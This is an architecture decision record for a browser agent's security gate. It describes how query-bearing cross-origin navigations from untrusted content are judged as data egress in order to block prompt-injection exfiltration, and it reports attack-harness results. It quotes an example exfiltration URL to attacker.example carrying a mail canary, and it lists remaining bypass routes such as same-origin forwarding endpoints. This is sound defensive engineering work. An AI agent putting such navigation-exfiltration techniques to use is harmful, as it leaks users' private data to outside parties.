# ADR 0017 — Navigation-as-egress classification (query-bearing cross-origin navigations judged as egress)

- **Date:** 2026-12-19
- **Status:** Accepted (fix ships; amends the M2-18 matrix's Navigate row for the egress-class subset)
- **Task:** M2-27; priced follow-on to M2-22 Slice 1 (PR #78)
- **Amends:** [ADR 0008](0008-bets-and-pillars.md) (Pillar 1 enforcement detail only; pillars unchanged)

## Context

The M2-18 enforcement gate (Slice 1, PR #71) auto-allows
`Navigate` in every trust×mode cell: navigation changes no
content and is the observe-mode baseline. The M2-22
fake-origin evaluation (PR #78,
`docs/research/2026-12-eval-harness-baselines.md`) measured the
cost of that baseline: the only defended compromises — 4 of 100
scenarios (4% ASR), 4 of 71 high-severity (5.6%) — were
direct-instruction navigation-exfiltration variants in which
the worst-case obedient driver navigates to
`https://attacker.example/collect?data=CANARY-MAIL-…` carrying
the mail canary in the query string. The gate could not
distinguish a benign navigation from a canary-bearing one, and
both pre-registered ASR gates still passed (≤10%), so the
residual was recorded as the measured leak and ticketed here
with the instruction to price it before closing it.

Three options were named when the ticket was cut:

1. **Egress-class destination checks on navigation** — reuse
   the confined egress policy's host allowlist
   (`EgressPolicy::confined`, `spiral-net`) at the navigation
   seam.
2. **Query-bearing cross-origin navigations from untrusted
   content as Egress-kind (Ask)** — reclassify the navigation
   by its destination shape and let the existing matrix row
   decide.
3. **Canary-shaped query detection at the gate** — inspect the
   query for secret-shaped payloads.

## Decision

**Option 2 ships, as a gate-level classification, not a
matrix change.** A `navigate` call whose `url` parameter is
query-bearing and cross-origin from the current page origin
is judged under the Egress row of the existing matrix:
untrusted content denies outright, trusted/unverified
Suggest/Act asks with a parameter-bound approval, Observe
denies. Plain navigation (no query), same-origin
query-bearing navigation, and fragment-only URLs are
untouched; the Navigate row's auto-allow is preserved for
everything that is not payload-bearing egress.

The classifier is
`spiral_agent::policy::navigation_as_egress(url, current_origin)`
on the canonical `spiral_core::Url`: an unparseable URL is
egress-class (fail closed), an empty query is not payload, and
the origin comparison is on serialised origins (scheme,
host, effective port; default ports elided). The gate applies
it only to the `navigate` tool with a string `url` parameter,
so no other tool's registered kind changes. The current
origin is an `AuthorizeCall` field supplied by the browser
process; `None` (a fresh tab) reads cross-origin, which is
the conservative direction.

### Why not the other two options

- **Option 1 (destination allowlist).** The confined egress
  policy answers a different question: which hosts and
  address classes may be dialled at all (SSRF confinement),
  not whether the navigation carries payload. As a gate rule
  it would either deny every cross-origin navigation (a
  catastrophic utility cost — following any link out would
  need an allowlist entry) or require a per-deployment host
  allowlist the gate does not own. The classification rule
  above keys on the shape that actually distinguishes the
  leak (payload-bearing, cross-origin) and leaves plain
  cross-origin navigation — the common benign case — free.
  The dial-time confined policy remains in place underneath
  (`AgentRuntime::confine_network_client`); this ADR does
  not move or weaken it.
- **Option 3 (canary-shaped detection).** Recorded as
  brittle, and rejected as such: any detector keyed on the
  payload's shape (secret-looking strings, canary patterns,
  entropy) is evadable by encoding and false-positives on
  legitimate encoded payloads. The shipped rule is
  shape-blind by construction — it keys on destination and
  query presence, never on content — so there is nothing to
  evade by re-encoding, and nothing to tune against the
  harness canaries.

### Measured cost (priced on the M2-22 harness)

Re-run on the identical pinned suites (100 attack scenarios,
6 utility tasks; method unchanged):

| Config | ASR | High-severity ASR | Utility | Unledgered egress |
|---|---|---|---|---|
| undefended | 100% (100/100) | 100% (71/71) | 6/6 (100%) | 73 |
| tool_filter | 66% (66/100) | 59% (42/71) | 5/6 (83%) | 43 |
| defended (M2-22, before) | 4% (4/100) | 5.6% (4/71) | 6/6 (100%) | 0 |
| defended (M2-27, after) | **0% (0/100)** | **0% (0/71)** | **6/6 (100%)** | **0** |

Utility drop: **0 pts** (gate ≤20 pts). Approvals median on
the utility suite: **0.5** (gate ≤3) — unchanged, because the
utility navigation is query-free and the three effectful
tasks each still cost exactly one approval. The four
navigation-exfiltration variants now deny as untrusted
egress; approvals requested on the attack suite are
unchanged at 40 (baiting + pivot families). Full method and
limits: `docs/research/2026-12-navigation-egress.md`.

The priced fix therefore costs no measured utility and
closes the measured residual entirely, so the
accept-the-residual branch of the ticket (an acceptance ADR
with the leak pinned) was not needed: the fix is cheaper
than the 5.6% high-severity ASR it removes.

## Consequences

- `capability(trust, mode, Navigate)` is still `Allow`
  everywhere: the matrix table itself is unchanged and its
  exhaustive tests still pin it. What changed is which row
  the gate consults for a payload-bearing navigation — the
  effective kind is computed in `EnforcementGate::authorize`
  and the denial/ask reasons name `Egress`, so the audit
  trail shows the reclassification rather than hiding it.
- Approved egress-class navigations are ledgered exactly
  like other approved executions (parameter digest only);
  `record_allowed` is not used for them.
- The known bypasses are recorded, not claimed away: data
  can still leave via a same-origin endpoint that forwards
  it (indistinguishable from a legitimate same-origin
  navigation by this gate), via fragments (never sent to
  the server, so not egress), or via the now-Ask path when
  a   human approves a query-bearing cross-origin navigation
  from trusted content. Those are the same residual shapes
  every approval-gated egress has; M2-22's harness does not
  model them and no number here claims otherwise.
- Wiring `current_origin` from the live tab into
  `AuthorizeCall` is browser-process work for the shell
  task that drives agent navigations against real pages;
  until then the harness and the browser-process tests
  supply it. A missing origin fails closed (cross-origin),
  so an unwired caller asks or denies rather than leaks.

## Wiring

Implemented by **M2-27** (`crates/spiral-agent/src/policy.rs`
classifier + colocated tests,
`crates/spiral-agent/src/gate.rs` effective-kind seam,
`crates/spiral-agent/src/eval_harness.rs` harness threading,
consumed by `crates/spiral-browser/src/agent.rs`). The
residual stays pinned by harness tests
(`navigation_egress_pinned_suite`, the defended-ASR-zero
assertions in `tests/eval_harness.rs`) either way — never
reclassified away as a non-compromise: the server-side
grader is unchanged and still counts a canary delivered by
any means as a compromise.
